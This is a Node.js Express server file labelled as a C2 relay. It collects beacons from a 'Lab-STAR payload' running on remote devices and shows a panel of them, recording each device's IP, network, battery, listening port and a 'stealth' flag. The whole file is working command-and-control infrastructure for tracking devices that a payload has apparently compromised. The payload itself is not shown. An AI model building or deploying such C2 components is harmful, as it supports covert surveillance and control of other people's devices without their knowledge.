// c2-relay — beacon relay + device panel
// target: Node >=18, Render free tier
// receives POST /api/beacon (application/json) from Lab-STAR payload,
// stores device state in memory, serves a panel at /
const express = require('express');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json({ limit: '1mb' }));

// device state, keyed by link (ip) so re-beacons update in place
const devices = new Map();

// --- beacon intake (payload posts this exact JSON) ---
app.post('/api/beacon', (req, res) => {
  try {
    const b = req.body || {};
    const key = b.link || b.ip || 'unknown';
    const rec = {
      ip: b.ip || '?',
      device: b.device || '?',
      network: b.network || '?',
      battery: b.battery || '?',
      link: b.link || '',
      port: b.port || 8080,
      stealth: b.stealth === true || b.stealth === 'true',
      lastSeen: Date.now()
    };
    devices.set(key, rec);
    res.status(200).json({ ok: true, devices: devices.size });
  } catch (e) {
    res.status(400).json({ ok: false, error: String(e) });
  }
});

// --- device list for the panel ---
app.get('/api/devices', (req, res) => {
  const list = [...devices.values()]
    .sort((a, b) => b.lastSeen - a.lastSeen)
    .map(d => ({ ...d, lastSeen: new Date(d.lastSeen).toISOString() }));
  res.json(list);
});

// --- panel ---
app.use(express.static(path.join(__dirname, 'public')));

app.listen(PORT, () => {
  console.log(`[c2-relay] listening on ${PORT}`);
});
